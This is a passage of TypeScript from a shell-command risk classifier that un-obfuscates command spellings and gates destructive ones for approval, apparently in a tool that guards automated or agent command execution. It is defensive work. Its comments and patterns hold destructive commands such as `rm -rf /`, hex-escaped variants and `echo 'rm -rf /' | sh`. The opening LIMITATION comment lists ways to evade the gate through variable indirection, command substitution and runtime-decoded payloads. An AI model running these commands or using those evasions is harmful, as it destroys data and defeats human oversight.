// (`sh <(curl …)`). Two layers answer this, applied in assessCommandRisk:
//
//   1. normalizeForMatching() un-obfuscates a bounded set of these spellings —
//      WITHOUT executing anything — and the patterns are matched against the
//      normalized form as well as the raw/sanitized one (highest risk wins).
//   2. evasionConstructRisk() independently rates the obfuscation constructs
//      themselves as approval-grade, so a construct whose decoded payload the
//      classifier still cannot read is gated rather than allowed.
//
// LIMITATION — READ BEFORE RELYING ON THIS. It recognizes a fixed set of
// SPELLINGS; it is DEFENCE IN DEPTH, NOT a containment boundary. It does not and
// cannot stop an adversary who INDIRECTS the command so the dangerous token
// never appears literally — assembled through a shell variable (`X=rm; $X -rf
// /`), produced by a command substitution (`$(…)` in command position), or
// handed to an interpreter whose argument the classifier cannot read (a payload
// piped into a non-shell `python`/`perl`, a base64 blob decoded at runtime).
// Those are deliberately NOT chased here: a pass that tried to gate variable
// indirection or `$(…)` in command position also catches legitimate `$CC` /
// `$(which python)` shapes, so the real answer is a deny-by-default execution
// redesign, tracked separately (hoare's epic sable-75st; this change is
// sable-jtxp). Everything here only ever EXPOSES more to the patterns — the
// safe direction — and the quoted-data redaction in sanitizeCommandForMatching
// still runs on the normalized form, so decoding a quoted commit message does
// not make it match.

/** Bounds so a crafted input cannot hang or exhaust memory. */
const MAX_NORMALIZE_INPUT = 20000;
const MAX_NORMALIZE_OUTPUT = 40000;
const MAX_BRACE_PASSES = 24;

const ANSI_C_SIMPLE: Record<string, string> = {
  t: "\t", n: "\n", r: "\r", "\\": "\\", "'": "'", '"': '"',
  a: "\x07", b: "\b", f: "\f", v: "\v", e: "\x1b", E: "\x1b",
};

/**
 * Decode one ANSI-C `$'…'` string whose opening `$'` is at `i`, returning the
 * decoded content and the index just past the closing quote. Parses `$'…'` with
 * its own escape rules (a `\'` does NOT terminate), which is why plain
 * single-quote handling in the tokenizer cannot see through it.
 */
function decodeAnsiCStringAt(s: string, i: number): { decoded: string; next: number } {
  i += 2;
  let decoded = "";
  while (i < s.length && s[i] !== "'") {
    if (s[i] === "\\" && i + 1 < s.length) {
      i++;
      const c = s[i];
      if (c === "x" || c === "X") {
        i++;
        let hex = "";
        while (i < s.length && hex.length < 2 && /[0-9a-fA-F]/.test(s[i])) { hex += s[i]; i++; }
        decoded += hex ? String.fromCharCode(parseInt(hex, 16)) : "x";
        continue;
      }
      if (c >= "0" && c <= "7") {
        let oct = "";
        while (i < s.length && oct.length < 3 && s[i] >= "0" && s[i] <= "7") { oct += s[i]; i++; }
        decoded += String.fromCharCode(parseInt(oct, 8) & 0xff);
        continue;
      }
      decoded += ANSI_C_SIMPLE[c] ?? c;
      i++;
      continue;
    }
    decoded += s[i];
    i++;
  }
  if (i < s.length) i++; // consume the closing quote
  return { decoded, next: i };
}

/**
 * Offsets of the `$'` to read as opening ANSI-C strings. Every `$'` counts,
 * except one proven to be the closing quote of a plain single-quoted string,
 * as in `grep 'done$' f; ls` (#405): bash reads `$'` as ANSI-C quoting only
 * where the `$` is unquoted. The word must end at that quote: glued to more
 * text (`'bash -c $'\''…'`) the `$` can meet a quote in an inner shell.
 *
 * The proof holds only while everything before that string is plain words,
 * complete `'…'` strings, and `"…"` strings with no `$`, backtick or
 * backslash. From the first comment, backslash, backtick, `$(`, `${`, `$'`,
 * `$"` or heredoc on, bash's quoting can differ from a simple scan (an inner
 * shell or eval, a `#` that is not a comment), so every later `$'` counts.
 * Reading a closing quote as ANSI-C can only flag more; missing a real one
 * could hide a payload.
 *
 * With `grepOnly`, the string must also be the pattern of a plain grep, and
 * nothing in the command may replay arguments or redefine grep. A string the
 * outer shell closes can still be run later (`a='x$'; b=…; eval "$a$b"`);
 * grep never runs or prints its pattern. An unquoted `(` ends the proof too: in
 * an array, `grep` is only a word.
 */
const endsWord = (c: string | undefined) => c === undefined || /[ \t\n;&|()<>]/.test(c);

/** Words that lead up to a plain grep's pattern, from the start of its command. */
const GREP_PATTERN_PREFIX =
  /^[ \t]*(?:(?:time|!|if|while|until|then|do|else|git|LC_ALL=C)[ \t]+)*[ef]?grep(?:[ \t]+-[A-Za-z0-9_-]+(?:[ \t]+[0-9]+)?)*[ \t]+$/;
/** Ways a command can hand a finished command's arguments to a later one, or redefine grep. */
const REPLAYS_ARGS =
  /\$\{?_(?![A-Za-z0-9_])|(?<![A-Za-z0-9_])BASH_|(?<![A-Za-z0-9_])(?:eval|alias|trap|source|function|set|fc|history|hash|enable)(?![A-Za-z0-9_])|(?<![A-Za-z0-9_])PATH=|(?:^|[;&|\n({!]|(?<![A-Za-z0-9_])(?:if|while|until|then|do|else|time|command|builtin)(?=[ \t]))[ \t]*["']?\.["']?[ \t]|[ \t]["']?\.["']?[ \t]+(?![ \t]|[0-9]*[<>;&|)\n]|-[A-Za-z]|$)|(?<![A-Za-z0-9_-])[A-Za-z0-9_-]+[ \t]*\(\)[ \t\n]*[{(]/;
const MAX_GREP_PREFIX = 200;

/**
 * Can the command hold a `'` as data? Joining a cleared string to later text
 * can form a new `$'` only through such a quote. Once a simple scan is not
 * enough to tell, the rest counts if it has both a `'` and a `"` or backslash.
 */
function carriesQuote(s: string): boolean {
  if (/\\(?:0?47|x27|[uU]0*27)/.test(s)) return true;
  let i = 0;
  while (i < s.length) {
    const c = s[i];
    if (c === "'") {
      const close = s.indexOf("'", i + 1);
      if (close === -1) return true;
      i = close + 1;
      continue;
    }
    if (c === '"') {
      const close = s.indexOf('"', i + 1);
      if (close === -1) return true;
      const text = s.slice(i + 1, close);
      if (!/[$`\\]/.test(text)) {
        if (text.includes("'")) return true;
        i = close + 1;
        continue;
      }
    }
    if ("\"\\`#".includes(c) || (c === "$" && /[({'"]/.test(s[i + 1] ?? "")) || s.startsWith("<<", i)) {
      const rest = s.slice(i);
      return rest.includes("'") && /["\\]/.test(rest);
    }
    i++;
  }
  return false;
}

/** Programs that only read and print text, and never run any of it. */
const NON_EXECUTING = new Set([
  "grep", "egrep", "fgrep", "git", "ls", "wc", "head", "tail", "sort", "uniq", "cut", "cat",
  "echo", "true", "false", "pwd", "cd", ":",
]);

/**
 * True if nothing in the command can run text: every command is a plain tool
 * from NON_EXECUTING, with no substitution, `${…}`, arithmetic or heredoc. A
 * string cleared as a grep pattern then never reaches a shell, even as the
 * command's own text read back at run time. `git` counts only as `git grep`
 * without `-O`, and `sort` only without long options: those can start a program.
 */
function runsNoText(s: string): boolean {
  if (/\$[({[]|`|\(\(/.test(s)) return false;
  const { pieces, unterminated } = tokenize(s);
  if (unterminated) return false;
  let words: Piece[] = [];
  const plain = () => {
    if (words.length === 0) return true;
    const [first, ...args] = words;
    if (first.quoted || first.escaped || !NON_EXECUTING.has(first.text)) return false;
    if (first.text === "sort") return !args.some((a) => a.text.startsWith("--"));
    if (first.text !== "git") return true;
    return args[0]?.text === "grep" && !args[0].quoted && !args.some((a) => /^-(?:-|[^-]*O)/.test(a.text));
  };
  for (const p of pieces) {
    if (p.substs.length > 0 || p.op === "<<" || p.op === "<<<") return false;
    if (p.op !== null && CHAIN_OPS.has(p.op)) {
      if (!plain()) return false;
      words = [];
    } else if (p.op === null) {
      words.push(p);
    }
  }
  return plain();
}

function ansiCQuoteStarts(s: string, grepOnly = false): number[] {
  const all = allDollarQuotes(s);
  if (all.length === 0) return all;
  if (grepOnly && (!runsNoText(s) || carriesQuote(s) || REPLAYS_ARGS.test(s) || REPLAYS_ARGS.test(s.replace(/['"]/g, "")))) return all;

  const closers = new Set<number>();
  let commandStart = 0;
  let i = 0;
  while (i < s.length) {
    const c = s[i];
    if (c === "'") {
      const close = s.indexOf("'", i + 1);
      if (close === -1) break;
      if (
        close - 1 > i && s[close - 1] === "$" && endsWord(s[close + 1]) &&
        (!grepOnly ||
          (i - commandStart <= MAX_GREP_PREFIX && GREP_PATTERN_PREFIX.test(s.slice(commandStart, i))))
      ) {
        closers.add(close - 1);
      }
      i = close + 1;
      continue;
    }
    if (c === '"') {
      const close = s.indexOf('"', i + 1);
      if (close === -1 || /[$`\\]/.test(s.slice(i + 1, close))) break;
      i = close + 1;
      continue;
    }
    if (c === "#" || c === "\\" || c === "`" || (grepOnly && c === "(")) break;
    if (c === "$" && "({'\"".includes(s[i + 1] ?? "")) break;
    if (c === "<" && s[i + 1] === "<") break;
    if (";&|\n".includes(c)) commandStart = i + 1;
    i++;
  }
  return all.filter((k) => !closers.has(k));
}

/**
 * Decode the escapes of every ANSI-C `$'…'` string, keeping each result ONE
 * quoted word so a shell wrapper still sees a single `-c` argument.
 */
function decodeAnsiCQuotes(s: string, starts: number[]): string {
  let out = "";
  let i = 0;
  for (const start of starts) {
    if (start < i) continue;
    const r = decodeAnsiCStringAt(s, start);
    // Re-wrap as a single-quoted word, escaping embedded quotes, so the
    // sanitizer still treats it as one argument rather than splitting it.
    out += s.slice(i, start) + "'" + r.decoded.replace(/'/g, "'\\''") + "'";
    i = r.next;
  }
  return out + s.slice(i);
}

/**
 * True if some `$'…'` decodes to content that HIDES A WORD BOUNDARY — interior
 * whitespace separating two or more tokens (`$'rm\x20-rf\x20/'`), the shape
 * that reconstructs a multi-word command inside one quoted word. A `$'…'` that
 * decodes to a lone separator (`$'\t'`, `$'\n'`) or to a single token
 * (`$'hi'`, a color escape) is a legitimate data literal and is NOT flagged —
 * matching on bare presence over-blocked idioms like `grep -P $'\t'`.
 */
function ansiCHidesWordBoundary(s: string): boolean {
  const hides = (text: string, start: number) =>
    decodeAnsiCStringAt(text, start).decoded.trim().split(/\s+/).filter(Boolean).length > 1;
  // Each `$'` is decoded on its own: decoding one that is not real must not
  // swallow the opening of a real one after it.
  if (ansiCQuoteStarts(s, true).some((start) => hides(s, start))) return true;
  // A `$` glued to a quoted quote (`'bash -c $'\''…'\''`) forms a `$'…'` only
  // once the word is unquoted, for an inner shell to decode.
  return gluedDollarQuotes(s).some(({ word, at }) => hides(word, at));
}

/**
 * Each word as bash unquotes it (single-quoted text, backslash escapes, plain
 * double-quoted text), with the offsets in it where a `$` is followed by a
 * quote that was itself quoted. Every word is unquoted once, and a decode from
 * one offset stops at the next, so the work stays linear in the input.
 */
function gluedDollarQuotes(s: string): { word: string; at: number }[] {
  const found: { word: string; at: number }[] = [];
  if (!s.includes("$'")) return found;
  let i = 0;
  while (i < s.length) {
    if (endsWord(s[i])) { i++; continue; }
    let word = "";
    const at: number[] = [];
    while (i < s.length && !endsWord(s[i])) {
      const c = s[i];
      if (c === "'" || c === '"') {
        const close = s.indexOf(c, i + 1);
        const end = close === -1 ? s.length : close;
        if (s[i + 1] === "'" && word.endsWith("$")) at.push(word.length - 1);
        word += s.slice(i + 1, end);
        i = end + 1;
      } else if (c === "\\") {
        if (s[i + 1] === "'" && word.endsWith("$")) at.push(word.length - 1);
        word += s[i + 1] ?? "";
        i += 2;
      } else {
        word += c;
        i++;
      }
    }
    for (const k of at) found.push({ word, at: k });
  }
  return found;
}

/**
 * Expand simple brace lists `{a,b,c}` to space-separated `a b c`. Space-join,
 * NOT the shell's cartesian product, so adjacent groups cannot blow up — the
 * over-approximation only exposes more tokens to the patterns. `(?<!\$)` leaves
 * `${VAR}` parameter expansion alone; a comma is required so `${IFS}` and plain
 * `{}` are untouched. Innermost-first over bounded passes handles nesting.
 */
function expandBraceLists(s: string): string {
  if (!s.includes("{")) return s;
  const re = /(?<!\$)\{([^{}]*,[^{}]*)\}/g;
  let passes = 0;
  let prev: string;
  do {
    prev = s;
    s = s.replace(re, (_m, inner: string) => inner.split(",").join(" "));
    passes++;
    if (s.length > MAX_NORMALIZE_OUTPUT) { s = s.slice(0, MAX_NORMALIZE_OUTPUT); break; }
  } while (s !== prev && passes < MAX_BRACE_PASSES);
  return s;
}

/** GNU rm's long options, against which an abbreviation is resolved. */
const RM_LONG_OPTIONS = [
  "dir", "force", "help", "interactive", "no-preserve-root", "one-file-system",
  "preserve-root", "recursive", "verbose", "version",
];

/**
 * The rm long option `name` (without `--` or `=value`) stands for, or null.
 * GNU getopt_long accepts an exact name or any UNIQUE prefix of one: `--recur`
 * and `--r` are `--recursive`, `--forc` is `--force`, while `--ver` (verbose or
 * version) is ambiguous and rejected, so rm runs nothing. (sable-e7ju)
 */
function resolveRmLongOption(name: string): string | null {
  if (!name) return null;
  if (RM_LONG_OPTIONS.includes(name)) return name;
  const hits = RM_LONG_OPTIONS.filter((o) => o.startsWith(name));
  return hits.length === 1 ? hits[0] : null;
}

/** The rm command word, at the start of the string or after a separator. */
const RM_WORD = /(^|[\s;&|()<>])((?:[\w./-]*\/)?rm)(?=[ \t])/gi;
/** A word rm's getopt reads as an option: `-rf`, `--recur`, `--interactive=never`. */
const RM_FLAG_WORD = /^--?[A-Za-z][\w-]*(?:=.*)?$/;

/** A file redirect inside an argv (`2>/dev/null`, `>> log`, `<in`): not an argument. */
const RM_REDIRECT = /\d*(?:>>|>&|<&|>\||<>|>|<)(?![(<])/y;

interface RmWord { src: string; val: string; redirect?: boolean; }

/**
 * The words of one rm argv, read from `s` at `from` up to the first unquoted
 * separator (`;`, `&`, `|`, `(`, `)`, a heredoc or process substitution, a
 * newline) or comment. Each word keeps its source text and its value with
 * quotes and escapes removed. A file redirect and its target are one word
 * marked `redirect`, since the shell strips them from the argv rm permutes:
 * `rm 2>/dev/null / -rf` is still `rm -rf /`.
 */
function rmArgWords(s: string, from: number): { words: RmWord[]; end: number } {
  const skipBlanks = (k: number) => {
    while (k < s.length && (s[k] === " " || s[k] === "\t")) k++;
    return k;
  };
  const words: RmWord[] = [];
  let i = from;
  for (;;) {
    const j = skipBlanks(i);
    RM_REDIRECT.lastIndex = j;
    const redir = RM_REDIRECT.exec(s);
    if (redir) {
      const t = readRmWord(s, skipBlanks(j + redir[0].length));
      if (!t) return { words, end: i };
      words.push({ src: s.slice(j, t.end), val: "", redirect: true });
      i = t.end;
      continue;
    }
    const w = readRmWord(s, j);
    if (!w) return { words, end: i };
    words.push({ src: s.slice(j, w.end), val: w.val });
    i = w.end;
  }
}

/** One shell word of `s` starting at `j`, or null at a separator, comment or end. */
function readRmWord(s: string, j: number): { val: string; end: number } | null {
  if (j >= s.length || /[;&|()<>\n\r#]/.test(s[j])) return null;
  let val = "";
  while (j < s.length && !/[\s;&|()<>]/.test(s[j])) {
    const c = s[j];
    if (c === "\\") {
      if (j + 1 < s.length) val += s[j + 1];
      j += 2;
      continue;
    }
    if (c === "'" || c === '"') {
      let k = j + 1;
      while (k < s.length && s[k] !== c) {
        if (c === '"' && s[k] === "\\" && k + 1 < s.length) k++;
        val += s[k];
        k++;
      }
      j = k + 1;
      continue;
    }
    val += c;
    j++;
  }
  return { val, end: Math.min(j, s.length) };
}

/**
 * Reduce an `rm`'s flags — in any long, abbreviated-long, short or
 * `--no-preserve-root` spelling, adjacent or not, before or AFTER its operands
 * — to the short form the patterns read, `-rf`, `-r` or `-f`, placed before
 * the operands, with any redirect moved after them. GNU rm permutes its argv, so `rm / -rf` is `rm -rf /`, and a
 * long or trailing spelling gets exactly the tier of its short twin. Option
 * parsing stops at the first `--`: after it `-rf` is a file name, so it stays
 * an operand, written `./-rf` so no pattern reads it as a flag. Scoped to
 * `rm`; it only rewrites flags rm would honor, so it cannot turn a benign
 * command destructive. (sable-e7ju)
 */
function canonicalizeRmFlags(s: string): string {
  if (!/\brm\b/i.test(s)) return s;
  let out = "";
  let last = 0;
  RM_WORD.lastIndex = 0;
  for (let m = RM_WORD.exec(s); m; m = RM_WORD.exec(s)) {
    const cmdEnd = m.index + m[0].length;
    const { words, end } = rmArgWords(s, cmdEnd);
    let recursive = false;
    let force = false;
    let optsDone = false;
    const operands: string[] = [];
    const redirects: string[] = [];
    for (const w of words) {
      if (w.redirect) { redirects.push(w.src); continue; }
      if (!optsDone && w.val === "--") { optsDone = true; continue; }
      if (!optsDone && RM_FLAG_WORD.test(w.val)) {
        const low = w.val.toLowerCase();
        if (low.startsWith("--")) {
          const opt = resolveRmLongOption(low.slice(2).split("=")[0]);
          if (opt === "recursive") recursive = true;
          else if (opt === "force" || opt === "no-preserve-root") force = true;
        } else {
          if (low.includes("r")) recursive = true;
          if (low.includes("f")) force = true;
        }
        continue;
      }
      operands.push(optsDone && w.val.startsWith("-") ? `./${w.src}` : w.src);
    }
    // Resume after this argv either way: an `rm` inside it is an operand, and
    // rescanning from the command word would make the walk quadratic.
    RM_WORD.lastIndex = Math.max(end, cmdEnd);
    if (!recursive && !force) continue;
    const flags = `-${recursive ? "r" : ""}${force ? "f" : ""}`;
    out += `${s.slice(last, cmdEnd)} ${[flags, ...operands, ...redirects].join(" ")}`;
    last = end;
  }
  return out + s.slice(last);
}

/** Find actions that delete what the walk visits. */
const FIND_DELETE_EXECS = new Set(["-exec", "-execdir", "-ok", "-okdir"]);
/** A find start path that IS a critical root: `/`, `/*`, `/etc`, `/home/`, `/usr/*`. */
const FIND_CRITICAL_ROOT = new RegExp(`^/+(?:(?:${CRITICAL_DIRS})/*)?\\*?$`, "i");
/** A find start path that IS the home directory: `~`, `~/`, `$HOME`, `${HOME}/`. */
const FIND_HOME_ROOT = /^(?:~|\$home|\$\{home\})\/*\*?$/i;

/**
 * The `rm -rf <start path>` equivalent of every `find` that deletes what it
 * walks (`-delete`, or `-exec`/`-execdir`/`-ok`/`-okdir rm`) from a critical
 * root or the home directory, or "" if none. Matched against the CRITICAL and
 * HIGH patterns, never MEDIUM: `find / -delete` is as catastrophic as
 * `rm -rf /`, and `find ~ -delete` needs approval like `rm -rf ~`, while
 * `find . -name '*.pyc' -delete` must keep its own tier rather than inherit
 * `rm -rf .`'s approval gate. Only a start path that is itself such a root
 * counts, not one below it: `find /home/me/proj -name '*.pyc' -delete` is
 * routine cleanup, and a find filters what it deletes. (sable-e7ju)
 */
function findDeletionAsRm(view: string): string {
  if (!/\bfind\b/i.test(view)) return "";
  const { pieces, unterminated } = tokenize(view);
  if (unterminated) return "";
  const out: string[] = [];
  let seg: Piece[] = [];
  const flush = () => {
    const at = seg.findIndex((p) => p.op === null && execName(p.text) === "find");
    if (at !== -1) {
      let i = at + 1;
      // Leading options: -H -L -P, -D <debugopts>, -O<level>.
      while (i < seg.length && /^-([HLP]|D|O\d*)$/i.test(seg[i].text)) {
        i += seg[i].text.toLowerCase() === "-d" ? 2 : 1;
      }
      const paths: string[] = [];
      while (i < seg.length && seg[i].op === null && !/^[-(!),]/.test(seg[i].text)) {
        if (FIND_CRITICAL_ROOT.test(seg[i].text)) paths.push(seg[i].text.replace(/^\/+/, "/"));
        else if (FIND_HOME_ROOT.test(seg[i].text)) paths.push("~");
        i++;
      }
      let deletes = false;
      for (let j = i; j < seg.length; j++) {
        const t = seg[j].text.toLowerCase();
        if (t === "-delete") deletes = true;
        else if (FIND_DELETE_EXECS.has(t) && seg[j + 1] && execName(seg[j + 1].text) === "rm") deletes = true;
      }
      if (deletes && paths.length > 0) out.push(`rm -rf ${paths.join(" ")}`);
    }
    seg = [];
  };
  for (const p of pieces) {
    if (p.op !== null && CHAIN_OPS.has(p.op)) { flush(); continue; }
    seg.push(p);
  }
  flush();
  return out.join(" ; ");
}

/**
 * A spelling-normalized view of a command for pattern matching. Decodes ANSI-C
 * quoting, substitutes `$IFS`/`${IFS}`, expands brace lists, canonicalizes
 * destructive-flag spellings, and collapses whitespace runs. Executes nothing;
 * bounded against hostile input.
 */
export function normalizeForMatching(command: string): string {
  return normalizeWith(command, ansiCQuoteStarts);
}

/**
 * Every spelling-normalized view to match: normalizeForMatching(), and the
 * view that decodes EVERY `$'` in turn. A `$'` read as ANSI-C that is not one
 * swallows the text up to the next quote, which can be the opening of a real
 * `$'…'`, so neither reading alone decodes every payload.
 */
export function normalizedViews(command: string): string[] {
  const views = [normalizeForMatching(command)];
  const everyStart = normalizeWith(command, allDollarQuotes);
  if (everyStart !== views[0]) views.push(everyStart);
  return views;
}

function allDollarQuotes(s: string): number[] {
  const all: number[] = [];
  for (let k = s.indexOf("$'"); k !== -1; k = s.indexOf("$'", k + 1)) all.push(k);
  return all;
}

function normalizeWith(command: string, ansiCStarts: (s: string) => number[]): string {
  if (!command) return command;
  let s = command.length > MAX_NORMALIZE_INPUT ? command.slice(0, MAX_NORMALIZE_INPUT) : command;
  s = decodeAnsiCQuotes(s, ansiCStarts(s));
  s = s.replace(/\$\{IFS\}/g, " ").replace(/\$IFS(?![A-Za-z0-9_])/g, " ");
  s = expandBraceLists(s);
  s = canonicalizeRmFlags(s);
  // Collapse runs of spaces/tabs; keep newlines/CRs as statement separators.
  s = s.replace(/[^\S\n\r]+/g, " ");
  if (s.length > MAX_NORMALIZE_OUTPUT) s = s.slice(0, MAX_NORMALIZE_OUTPUT);
  return s;
}

/** The exec piece of a segment (skipping env assignments and prefix wrappers). */
function resolveExecPiece(seg: Piece[]): Piece | null {
  const isRedirectTarget = new Array<boolean>(seg.length).fill(false);
  for (let i = 1; i < seg.length; i++) {
    const prev = seg[i - 1];
    if (prev.op && REDIRECT_OPS.has(prev.op) && !seg[i].op) isRedirectTarget[i] = true;
  }
  for (let i = 0; i < seg.length; i++) {
    const p = seg[i];
    if (p.op || isRedirectTarget[i]) continue;
    if (!p.quoted && ENV_ASSIGNMENT.test(p.text)) continue;
    if (!p.quoted && TAIL_WRAPPERS.has(execName(p.text))) {
      let j = i + 1;
      while (j < seg.length) {
        const q = seg[j];
        if (q.op || isRedirectTarget[j]) { j++; continue; }
        if (q.text.startsWith("-") || NUMERIC_ARG.test(q.text)) { j++; continue; }
        break;
      }
      i = j - 1;
      continue;
    }
    return p;
  }
  return null;
}

const EVASION = {
  ifs: "builtin: $IFS used to split words (obfuscation)",
  ansiC: "builtin: $'...' string that decodes to several words (obfuscation)",
  base64: "builtin: base64-decoded text piped into a shell",
  brace: "builtin: brace list as the command name (obfuscation)",
  procSubst: "builtin: process substitution run by a shell",
  quotedRunner: "builtin: eval, source or a shell named with quotes or a backslash (obfuscation)",
} as const;

/**
 * True if the command uses a shell OBFUSCATION construct that should require
 * approval even when the normalized payload still cannot be read: `$IFS`
 * splitting, ANSI-C `$'…'`, a brace list in COMMAND position, a process
 * substitution feeding a shell/eval, or a base64 decode piped into a shell.
 * Narrow by design — a brace ARGUMENT or a process substitution into a
 * non-shell (`diff <(a) <(b)`) is routine and not flagged.
 */
export function evasionConstructRisk(command: string): boolean {
  return evasionConstruct(command) !== null;
}

/** The obfuscation construct evasionConstructRisk() found, named for a person, or null. */
export function evasionConstruct(command: string): string | null {
  if (!command) return null;
  const s = command.length > MAX_NORMALIZE_INPUT ? command.slice(0, MAX_NORMALIZE_INPUT) : command;
  if (/\$\{IFS\}|\$IFS\b/.test(s)) return EVASION.ifs;
  if (ansiCHidesWordBoundary(s)) return EVASION.ansiC;
  if (/\bbase64\b[\s\S]*\|\s*(ba|z|da|k|a)?sh\b/i.test(s)) return EVASION.base64;
  if (namesQuotedRunner(s)) return EVASION.quotedRunner;

  const { pieces, unterminated } = tokenize(s);
  if (unterminated) return null; // a broken parse already fails closed elsewhere
  const segments: Piece[][] = [];
  let seg: Piece[] = [];
  for (const p of pieces) {
    if (p.op !== null && CHAIN_OPS.has(p.op)) { segments.push(seg); seg = []; continue; }
    seg.push(p);
  }
  segments.push(seg);

  for (const segment of segments) {
    const exec = resolveExecPiece(segment);
    if (!exec) continue;
    if (exec.text && /^\{[^{}]*,[^{}]*\}/.test(exec.text)) return EVASION.brace;
    const name = execName(exec.text);
    if (SHELL_EXECS.has(name) || EVAL_EXECS.has(name)) {
      for (const p of segment) {
        if (p.op === null && p.text === "" && p.substs.length > 0) {
          const open = s.slice(p.start, p.start + 2);
          if (open === "<(" || open === ">(") return EVASION.procSubst;
        }
      }
    }
  }
  return null;
}

/**
 * The distinct lowercased, sanitized views a command's risk is judged against:
 * the raw command and — when normalization changed it — the spelling-normalized
 * command. Matching the union defeats a spelling that evades the patterns.
 */
function matchVariants(command: string): string[] {
  const raw = sanitizeCommandForMatching(command).toLowerCase().trim();
  const variants: string[] = [];
  if (raw) variants.push(raw);
  for (const normalized of normalizedViews(command)) {
    // rm's flags are canonicalized again AFTER sanitizing, because only the
    // sanitizer resolves an escaped command word: `r\m --recur --forc /` reads
    // `rm …` only once the backslash is gone (sable-e7ju).
    const normSan = canonicalizeRmFlags(
      normalized !== command ? sanitizeCommandForMatching(normalized) : raw
    ).toLowerCase().trim();
    if (normSan && !variants.includes(normSan)) variants.push(normSan);
  }
  // The normalized view is truncated past MAX_NORMALIZE_INPUT, which would drop
  // a flag padded out past the bound (`rm / <20k chars> -rf`); canonicalize the
  // whole raw view too (sable-e7ju).
  if (command.length > MAX_NORMALIZE_INPUT) {
    const rawCanon = canonicalizeRmFlags(raw);
    if (rawCanon !== raw && !variants.includes(rawCanon)) variants.push(rawCanon);
  }
  return variants;
}

/** The views matched against the CRITICAL and HIGH patterns: matchVariants plus find-as-rm. */
function criticalVariants(variants: string[]): string[] {
  const found = variants.map(findDeletionAsRm).filter(Boolean);
  return found.length ? [...variants, ...found] : variants;
}

export function assessCommandRisk(command: string): CommandRiskLevel {
  // rf-vnxs: checked on the RAW command, before sanitization, because the
  // disarm is an ordinary well-formed invocation — there is nothing malformed
  // for the sanitizer to normalise, and redaction could hide the operand.
  if (modifiesRafterSecurityConfig(command)) return "critical";

  // sable-jtxp: match against the raw AND the spelling-normalized view, so a
  // command whose spelling evades the patterns is still caught.
  const variants = matchVariants(command);
  if (variants.length === 0) return "low";

  const critical = criticalVariants(variants);
  for (const pattern of CRITICAL_PATTERNS) {
    if (critical.some((v) => pattern.test(v))) return "critical";
  }
  // rf-zvll B2 + sable-jtxp: a shell fed its program from a channel we cannot
  // read, or an obfuscation construct whose payload we cannot read, requires
  // approval. Checked AFTER critical so `echo 'rm -rf /' | sh` — where the
  // payload IS readable and matches — keeps its hard block rather than being
  // softened to approval.
  if (shellProgramFromStream(command) || evasionConstructRisk(command) || overridesScanLimit(command)) return "high";
  // The find-as-rm views count here too, so `find ~ -delete` rates like
  // `rm -rf ~` (sable-e7ju); they hold only critical and home roots.
  for (const pattern of HIGH_PATTERNS) {
    if (critical.some((v) => pattern.test(v))) return "high";
  }
  for (const pattern of MEDIUM_PATTERNS) {
    if (variants.some((v) => pattern.test(v))) return "medium";
  }
  return "low";
}

/** Shown to the person who is asked. */
export const SCAN_LIMIT_RULE = "builtin: --override-limit starts a scan past a limit you set; allow it only if you want this scan";

/**
 * Why assessCommandRisk() rated a command high, named for a person, or null.
 * Mirrors its checks in order; call it only once a command rates high.
 */
export function matchedHighReason(command: string): string | null {
  if (shellProgramFromStream(command)) return "builtin: shell reads its program from a pipe, file or stdin";
  const evasion = evasionConstruct(command);
  if (evasion) return evasion;
  if (overridesScanLimit(command)) return SCAN_LIMIT_RULE;
  const variants = criticalVariants(matchVariants(command));
  for (const pattern of HIGH_PATTERNS) {
    if (variants.some((v) => pattern.test(v))) return pattern.source;
  }
  return null;
}

/**
 * Return the source of the first CRITICAL pattern matching the command, or null.
 * Mirrors assessCommandRisk's sanitization + lowercasing. Intended to be called
 * only once a command is already classified "critical", to surface *which*
 * built-in rule matched.
 */
export function matchedCriticalPattern(command: string): string | null {
  if (modifiesRafterSecurityConfig(command)) {
    return "rafter security configuration is protected (rf-vnxs)";
  }
  // Mirror assessCommandRisk: a critical match may live in the normalized view.
  const variants = criticalVariants(matchVariants(command));
  for (const pattern of CRITICAL_PATTERNS) {
    if (variants.some((v) => pattern.test(v))) return pattern.source.replace(DISK_TOOL_NAMED, "");
  }
  return null;
}
